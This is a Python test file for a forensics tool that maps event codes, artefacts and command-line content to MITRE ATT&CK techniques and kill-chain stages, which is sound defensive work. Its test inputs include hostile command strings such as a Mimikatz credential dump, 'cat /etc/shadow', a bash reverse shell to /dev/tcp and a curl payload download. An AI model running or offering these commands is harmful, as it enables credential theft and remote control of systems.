"""Phase 0 tests — authoritative ATT&CK + kill-chain mapping layer.

Covers the four gaps from the endpoint-forensics plan:
  Gap 1: per-IoC technique/tactic/kill-chain-phase at extraction time
  Gap 2: IOC_TO_STAGES vocabulary aligned with IoCType.value
  Gap 3: automatic kill-chain stage inference in add_findings
  Gap 4: the two MITRE maps re-pointed to one source of truth
Plus the async-awareness of the exception/limit wrappers (Phase 2-5 prerequisite).
"""

import asyncio
import inspect
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent.parent))

from src.clients.common.attack_mapping import (
    CONTENT_PATTERNS,
    EVENT_CODE_MAP,
    enrich,
    normalize_tactic,
)
from src.clients.common.cyber_kill_chain import CyberKillChainClient, KillChainStage
from src.clients.common.ioc_analysis import IoCAnalysisClient
from src.storage.models import IoC, IoCSource, IoCType, Severity, SourceType
from src.storage.smart_extractor import MITRE_EVENT_MAPPING, SmartExtractor

# ---------------------------------------------------------------------------
# attack_mapping.enrich()
# ---------------------------------------------------------------------------


def test_enrich_event_code_4698():
    techniques, tactics, phases = enrich(event_code="4698")
    assert techniques == ["T1053.005"]
    assert tactics == ["Persistence"]
    assert phases == ["INSTALLATION"]


def test_enrich_event_code_accepts_int():
    techniques, _, _ = enrich(event_code=4698)
    assert techniques == ["T1053.005"]


def test_enrich_artefact_taskscheduler():
    techniques, tactics, phases = enrich(artefact="Windows.System.TaskScheduler")
    assert "T1053.005" in techniques
    assert "Persistence" in tactics
    assert "INSTALLATION" in phases


def test_enrich_content_mimikatz():
    techniques, tactics, phases = enrich(content="C:\\tools\\Mimikatz.exe sekurlsa::logonpasswords")
    assert "T1003.001" in techniques
    assert "Credential Access" in tactics
    assert "ACTIONS_ON_OBJECTIVES" in phases


def test_enrich_content_match_is_case_insensitive():
    techniques, _, _ = enrich(content="powershell -encodedcommand JABzAGUAYwA=")
    assert "T1027" in techniques


def test_enrich_ioc_type_hint_only_when_nothing_else():
    techniques, tactics, _ = enrich(ioc_type="scheduled_task")
    assert techniques == ["T1053.005"]
    assert tactics == ["Persistence"]

    # The hint must NOT fire when a stronger signal already matched
    techniques, _, _ = enrich(event_code="4625", ioc_type="scheduled_task")
    assert techniques == ["T1110"]


def test_enrich_no_signal_returns_empty():
    assert enrich() == ([], [], [])
    assert enrich(event_code="999999", content="benign text") == ([], [], [])


def test_explicit_kill_chain_override_wins():
    from src.clients.common.attack_mapping import TechniqueRef, _phase_for

    ref = TechniqueRef("T1566", "Initial Access", "Phishing", kill_chain="DELIVERY")
    assert _phase_for(ref) == "DELIVERY"


# ---------------------------------------------------------------------------
# Gap 4 — re-point shims preserve strings and shape
# ---------------------------------------------------------------------------


def test_event_mapping_strings_preserved():
    assert MITRE_EVENT_MAPPING["4698"]["tactic"] == "Persistence"
    assert MITRE_EVENT_MAPPING["4688"]["tactic"] == "Execution"
    assert MITRE_EVENT_MAPPING["4625"]["tactic"] == "Credential Access"
    for entry in MITRE_EVENT_MAPPING.values():
        assert set(entry) == {"technique", "tactic", "name"}


def test_attack_mapping_strings_preserved():
    mapping = IoCAnalysisClient.MITRE_ATTACK_MAPPING
    assert mapping["4688"]["tactic"] == "Execution"
    assert mapping["4688"]["name"] == "Command and Scripting Interpreter"
    assert mapping["4104"]["tactic"] == "Execution"
    assert mapping["1102"]["tactic"] == "Defense Evasion"
    for entry in mapping.values():
        assert set(entry) == {"technique", "tactic", "name"}


def test_4624_deliberate_initial_access_correction():
    # Deliberate, documented semantic fix: T1078 Valid Accounts is initial_access.
    assert MITRE_EVENT_MAPPING["4624"]["tactic"] == "Initial Access"
    assert IoCAnalysisClient.MITRE_ATTACK_MAPPING["4624"]["tactic"] == "Initial Access"


def test_content_patterns_shim_preserves_keys():
    shim = IoCAnalysisClient.MITRE_CONTENT_PATTERNS
    assert set(shim) == set(CONTENT_PATTERNS)
    # Original mixed-case keys preserved byte-identically
    assert "MiniDumpWriteDump" in shim
    assert "-EncodedCommand" in shim
    assert shim["mimikatz"]["tactic"] == "Credential Access"


def test_drift_guard_maps_are_subsets_of_event_code_map():
    assert set(MITRE_EVENT_MAPPING) <= set(EVENT_CODE_MAP)
    assert set(IoCAnalysisClient.MITRE_ATTACK_MAPPING) <= set(EVENT_CODE_MAP)


def test_analyze_path_emits_title_case_tactics():
    client = IoCAnalysisClient.__new__(IoCAnalysisClient)
    events = [{"_source": {"event": {"code": "4688"}, "message": ""}}]
    techniques = client._map_to_mitre_attack(events)
    assert techniques, "4688 should map"
    assert techniques[0]["tactic"] == "Execution"
    assert techniques[0]["technique_name"] == "Command and Scripting Interpreter"


# ---------------------------------------------------------------------------
# normalize_tactic
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "raw",
    ["Defense Evasion", "defense-evasion", "defense_evasion", "DEFENSE EVASION"],
)
def test_normalize_tactic_folds_all_forms(raw):
    assert normalize_tactic(raw) == "defense_evasion"


def test_normalized_tactics_are_kill_chain_keys():
    for ref in EVENT_CODE_MAP.values():
        assert normalize_tactic(ref.tactic) in CyberKillChainClient.MITRE_TO_KILL_CHAIN, ref.tactic


# ---------------------------------------------------------------------------
# Gap 2 — IOC_TO_STAGES aliases
# ---------------------------------------------------------------------------


def test_ioc_to_stages_ioctype_aliases():
    stages = CyberKillChainClient.IOC_TO_STAGES
    assert stages["hash"] == stages["file_hash"]
    assert stages["user"] == stages["user_account"]
    assert stages["service"] == stages["service_name"]
    assert KillChainStage.EXPLOITATION in stages["process"]
    assert KillChainStage.EXPLOITATION in stages["commandline"]
    # Loose legacy keys must survive (no regression)
    for legacy in ("file_hash", "user_account", "service_name", "c2_domain"):
        assert legacy in stages


def test_identify_stage_from_iocs_hits_ioctype_vocab():
    result = CyberKillChainClient.identify_stage_from_iocs(
        [{"type": "hash", "value": "d" * 40}, {"type": "user", "value": "eviladmin"}]
    )
    assert "INSTALLATION" in result["identified_stages"]


# ---------------------------------------------------------------------------
# Gap 1 — extraction carries technique + tactic + phase
# ---------------------------------------------------------------------------


def test_models_new_fields_default_empty():
    ioc = IoC(type=IoCType.HASH, value="a" * 40)
    assert ioc.tactics == []
    assert ioc.kill_chain_phases == []


def test_merge_with_unions_tactics_and_phases():
    src = IoCSource(tool="t1", source_type=SourceType.ELASTICSEARCH)
    a = IoC(
        type=IoCType.HASH, value="a" * 40, sources=[src], tactics=["Persistence"], kill_chain_phases=["INSTALLATION"]
    )
    b = IoC(
        type=IoCType.HASH,
        value="a" * 40,
        sources=[IoCSource(tool="t2", source_type=SourceType.VELOCIRAPTOR)],
        tactics=["Credential Access"],
        kill_chain_phases=["ACTIONS_ON_OBJECTIVES"],
    )
    a.merge_with(b)
    assert set(a.tactics) == {"Persistence", "Credential Access"}
    assert set(a.kill_chain_phases) == {"INSTALLATION", "ACTIONS_ON_OBJECTIVES"}


def test_es_extraction_event_code_leg():
    extractor = SmartExtractor()
    results = {
        "hits": {
            "hits": [
                {
                    "_source": {
                        "event": {"code": "4698"},
                        "user": {"name": "taskadmin"},
                        "message": "A scheduled task was created.",
                    }
                }
            ]
        }
    }
    iocs = extractor.extract_iocs_from_elasticsearch(results)
    users = [i for i in iocs if i.type == IoCType.USER]
    assert users, "user IoC should be extracted"
    assert users[0].mitre_techniques == ["T1053.005"]
    assert users[0].tactics == ["Persistence"]
    assert users[0].kill_chain_phases == ["INSTALLATION"]


def test_es_extraction_content_leg():
    extractor = SmartExtractor()
    results = {
        "hits": {
            "hits": [
                {
                    "_source": {
                        "process": {"command_line": "powershell.exe -EncodedCommand JABzAGUAYwA="},
                        "message": "",
                    }
                }
            ]
        }
    }
    iocs = extractor.extract_iocs_from_elasticsearch(results)
    cmds = [i for i in iocs if i.type == IoCType.COMMANDLINE]
    assert cmds, "commandline IoC should be extracted"
    assert "T1027" in cmds[0].mitre_techniques
    assert "Defense Evasion" in cmds[0].tactics


def test_vr_extraction_artefact_leg():
    extractor = SmartExtractor()
    results = {
        "artifact": "Windows.System.TaskScheduler",
        "events": [{"Name": "EvilUpdater", "FullPath": "C:\\Windows\\Tasks\\evil.job"}],
    }
    iocs = extractor.extract_iocs_from_velociraptor(results)
    assert iocs, "VR IoCs should be extracted"
    for ioc in iocs:
        assert ioc.mitre_techniques == ["T1053.005"], ioc
        assert ioc.tactics == ["Persistence"]
        assert ioc.kill_chain_phases == ["INSTALLATION"]


def test_vr_extraction_artifact_kwarg():
    extractor = SmartExtractor()
    iocs = extractor.extract_iocs_from_velociraptor(
        {"events": [{"Name": "EvilUpdater"}]},
        artifact="Windows.System.TaskScheduler",
    )
    assert iocs and iocs[0].mitre_techniques == ["T1053.005"]


def test_event_code_branch_still_wins_for_techniques():
    extractor = SmartExtractor()
    ioc = extractor._create_ioc(
        "taskadmin",
        IoCType.USER,
        SourceType.ELASTICSEARCH,
        "es",
        None,
        {"field": "user.name", "event_code": "4625"},
    )
    assert ioc.mitre_techniques == ["T1110"]


# ---------------------------------------------------------------------------
# Gap 3 — add_findings kill-chain hook
# ---------------------------------------------------------------------------


@pytest.fixture
def state_client(tmp_path):
    from src.storage.config import StorageConfig
    from src.storage.investigation_state import InvestigationStateClient

    config = StorageConfig(base_path=tmp_path / "storage")
    config.ensure_directories()
    client = InvestigationStateClient(config=config)
    client.create_investigation(name="phase0-test", description="kill chain hook test", severity=Severity.MEDIUM)
    return client


ES_4698_RESULTS = {
    "hits": {
        "hits": [
            {
                "_source": {
                    "event": {"code": "4698"},
                    "user": {"name": "taskadmin"},
                    "message": "A scheduled task was created.",
                }
            }
        ]
    }
}


def test_add_findings_infers_kill_chain_stages(state_client):
    summary = state_client.add_findings(SourceType.ELASTICSEARCH, "test_hunt", ES_4698_RESULTS, "4698 hunt")
    assert summary["iocs_added"] > 0
    assert "INSTALLATION" in summary["kill_chain_stages"]
    inv = state_client.active_investigation
    assert "INSTALLATION" in inv.manifest.kill_chain_stages


def test_add_findings_hook_adds_no_extra_saves(state_client, monkeypatch):
    # Pre-existing baseline (measured on main before Phase 0): add_findings
    # triggers exactly 2 save_state calls — one inside add_iocs, one at the
    # end of add_findings. The kill-chain hook must not add any more.
    calls = {"n": 0}
    original = state_client.save_state

    def counting_save():
        calls["n"] += 1
        return original()

    monkeypatch.setattr(state_client, "save_state", counting_save)
    state_client.add_findings(SourceType.ELASTICSEARCH, "test_hunt", ES_4698_RESULTS)
    assert calls["n"] == 2, "kill-chain hook must not add extra save_state calls"


def test_add_findings_hook_failure_preserves_findings(state_client, monkeypatch):
    def boom(*args, **kwargs):
        raise RuntimeError("mapping exploded")

    monkeypatch.setattr(CyberKillChainClient, "identify_stage_from_iocs", boom)
    summary = state_client.add_findings(SourceType.ELASTICSEARCH, "test_hunt", ES_4698_RESULTS)
    assert "error" not in summary
    assert summary["iocs_added"] > 0


def test_add_findings_no_stage_for_unmapped(state_client):
    summary = state_client.add_findings(
        SourceType.ELASTICSEARCH,
        "test_hunt",
        {"hits": {"hits": []}},
        "empty hunt",
    )
    assert summary.get("kill_chain_stages", []) == []


# ---------------------------------------------------------------------------
# Async-aware exception/limit wrappers (Phase 2-5 prerequisite)
# ---------------------------------------------------------------------------


def _compose(func):
    from src.clients.exceptions import handle_search_exceptions, limit_tool_response

    return handle_search_exceptions(limit_tool_response(func))


def test_wrappers_async_tool_returns_real_result():
    async def fake_tool(x: int = 1) -> dict:
        return {"total_hits": x}

    wrapped = _compose(fake_tool)
    assert inspect.iscoroutinefunction(wrapped), "async tools must stay coroutine functions"
    assert asyncio.run(wrapped(x=7)) == {"total_hits": 7}


def test_wrappers_async_tool_error_handled():
    async def broken_tool() -> dict:
        raise ValueError("kaput")

    wrapped = _compose(broken_tool)
    result = asyncio.run(wrapped())
    assert isinstance(result, list)
    assert "kaput" in result[0].text


def test_wrappers_sync_tool_unchanged():
    def sync_tool() -> dict:
        return {"total_hits": 2}

    wrapped = _compose(sync_tool)
    assert not inspect.iscoroutinefunction(wrapped)
    assert wrapped() == {"total_hits": 2}


# ---------------------------------------------------------------------------
# WS-3a — CONTENT_PATTERNS must cover Linux behaviours, and the ioc_analysis
# content scan must read auditbeat process.title / process.name (no command_line).
# ---------------------------------------------------------------------------


def test_content_patterns_cover_linux_behaviours():
    techs, _, _ = enrich(content="base64 -d /var/tmp/.cache/payload")
    assert "T1140" in techs
    techs, _, _ = enrich(content="cat /etc/shadow")
    assert "T1003.008" in techs
    techs, _, _ = enrich(content="bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'")
    assert "T1059.004" in techs
    techs, _, _ = enrich(content="curl -o /tmp/x http://10.50.1.99/payload")
    assert "T1105" in techs


def test_ioc_analysis_maps_auditd_process_title_and_name():
    from src.clients.common.ioc_analysis import IoCAnalysisClient

    an = IoCAnalysisClient.__new__(IoCAnalysisClient)
    event = {
        "_source": {
            "event": {"module": "auditd"},
            "process": {"title": "base64 -d /var/tmp/.cache/x", "name": "base64"},
        }
    }
    techs = an._map_to_mitre_attack([event])
    assert "T1140" in {t["technique_id"] for t in techs}
